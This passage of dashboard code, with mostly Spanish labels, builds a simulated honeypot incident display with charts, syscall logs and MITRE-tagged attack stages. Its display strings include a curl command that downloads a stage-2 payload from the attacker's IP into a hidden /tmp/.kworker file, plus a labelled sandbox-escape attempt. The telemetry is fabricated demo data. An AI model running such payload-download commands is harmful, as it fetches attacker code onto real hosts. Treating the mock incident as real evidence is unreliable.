        bannerTitle: 'HONEYPOT WAR ROOM // DECOY SANDBOX ENCLAVE',
        countermeasureName: 'Sandbox Honeypot Cowrie & Extracción eBPF',
        countermeasureEnclave: `Cowrie-DMZ-01 (10.0.99.5:443)`,
        simulatedEndpoint: `https://${incDomain}:443`,
        networkLinkText: `${incident.sourceIp} <── TCP ──> 10.0.99.5:443`,
        chartTitle: 'TELEMETRÍA DE RED EN TIEMPO REAL // INGRESS THROUGHPUT & DESCARTE',
        chartSubTitle: 'Muestreo a 60 FPS (Loopback eBPF)',
        series1Name: 'Ingress KB/s',
        series1Data: [12, 18, 45, 98, 142, 60, 15],
        series1Color: '#06b6d4',
        series2Name: 'Paquetes Descartados (%)',
        series2Data: [0, 2, 8, 40, 95, 100, 100],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'PAQUETES CAPTURADOS',
            value: `${packets}`,
            unit: 'pkts',
            sub: 'Ingress socket Cowrie-01',
            iconType: 'activity',
          },
          {
            label: 'ANCHO DE BANDA RX',
            value: `${kbs}`,
            unit: 'KB',
            sub: 'Throughput volcado a memoria',
            iconType: 'layers',
          },
          {
            label: 'CUOTA CGROUP V2 (RAM)',
            value: `${ramMb} MB`,
            unit: '/ 512 MB',
            sub: 'Límite duro de memoria activo',
            iconType: 'cpu',
          },
          {
            label: 'ESTADO DE CUARENTENA',
            value: 'SANDBOX ACTIVO',
            sub: 'Trampa de ejecución volátil',
            iconType: 'lock',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:02',
            syscall: 'sys_socket(AF_INET, SOCK_STREAM, 0)',
            args: `fd: 3 -> bind(${incident.sourceIp}:${incident.targetedPort})`,
            cgroupStatus: 'MEMORY: 42MB // ALLOW',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:08',
            syscall: 'sys_read(fd: 3, buffer, 4096)',
            args: `HTTP/1.1 POST /api/v1/query [mTLS Encapsulated]`,
            cgroupStatus: 'MEMORY: 78MB // MIRRORED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:14',
            syscall: 'sys_execve("/usr/bin/curl", ["-fsSL", ...], ...)',
            args: `curl http://${incident.sourceIp}/stage2.bin -o /tmp/.kworker`,
            cgroupStatus: 'MEMORY: 124MB // TRAPPED',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:22',
            syscall: 'sys_bpf(BPF_PROG_LOAD, ptrace_exploit_struct)',
            args: 'Syscall anómala intentando vulnerar cgroup v2 namespace',
            cgroupStatus: 'MEMORY: 182MB // CRITICAL_ALERT',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'cgroup.freeze = 1 && kill -9 <malicious_pid>',
            args: 'Congelación de socket ejecutada por Sentinel Kernel Engine',
            cgroupStatus: 'CPU: 0.0% // QUOTA_LOCKED',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Infiltración Inicial en Socket DMZ Cowrie-01',
            commandSnippet: `SSH/HTTP -> ${incident.sourceIp}:${incident.targetedPort} [SYN_RECEIVED]`,
            capturedArtifact: `Probing de puertos: ${incident.targetedPort} (${incident.networkProtocol}). Escaneo completado.`,
            mitreTactic: 'T1595.002: Active Scanning',
            analystAssessment: `Análisis SecOps: El vector procedente de ${incident.sourceLocation} (${incident.sourceCountry}) ha establecido handshake con el señuelo. Está sondeando variables de entorno en espacio de usuario. Los filtros eBPF en ingress están clonando los descriptores de archivo sin permitir persistencia en disco anfitrión.`,
          },
          stage2: {
            title: 'Descarga de Payload Secundario (Stage 2 Stager)',
            commandSnippet: `curl -fsSL http://${incident.sourceIp}/stage2_${incident.id.toLowerCase()}.bin -o /tmp/.kworker`,
            capturedArtifact: `SHA-256 interceptado en memoria volátil: ${incident.payloadHashSha256}`,
            mitreTactic: 'T1105: Ingress Tool Transfer',
            analystAssessment: `Análisis SecOps: Descarga de binario detectada. El atacante ha invocado curl hacia su infraestructura C2 externa. El hash SHA-256 (${incident.payloadHashSha256.substring(0, 16)}...) ha sido capturado en memoria volátil de forma transparente.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Escape de Contenedor Sandbox',
            commandSnippet: `sys_bpf(BPF_PROG_LOAD, ...) -> PTRACE_TRACEME -> cgroup_escape_trigger`,
            capturedArtifact: `Descriptor de socket alterado hacia namespace de host raíz [BLOQUEADO]`,
            mitreTactic: 'T1611: Escape to Host',
            analystAssessment: `Alerta SecOps: El malware ha intentado invocar la llamada a sistema sys_bpf(BPF_PROG_LOAD) para romper el aislamiento del cgroup v2 y escapar hacia el host raíz. Se requiere la congelación preventiva inmediata del socket.`,
            isCriticalAlert: true,
            alertTitle: 'INTENTO DE ESCAPE DE SANDBOX DETECTADO',
            alertDescription: `El vector malicioso ha ejecutado la syscall sys_bpf para corromper el namespace cgroup v2 y migrar al host anfitrión.`,
            remediationAction: 'AUTORIZAR CONGELACIÓN INMEDIATA (KILL -9 & CGROUP FREEZE)',
          },
          stage4: {
            title: 'Neutralización Defensiva y Volcado Forense Completo',
            commandSnippet: `cgroup.freeze = 1 && kill -9 <malicious_pid> -> Dump de memoria completado`,
            capturedArtifact: `DUMP RAW: 4.8MB de artefactos, llamadas a sistema y claves de sesión extraídas`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Neutralización defensiva completada con éxito. Proceso congelado en cgroup, volcado de memoria asegurado y evidencia indexada en el dictamen forense inmutable DuckDB.`,
          },
        },
      };
    }
  }
}
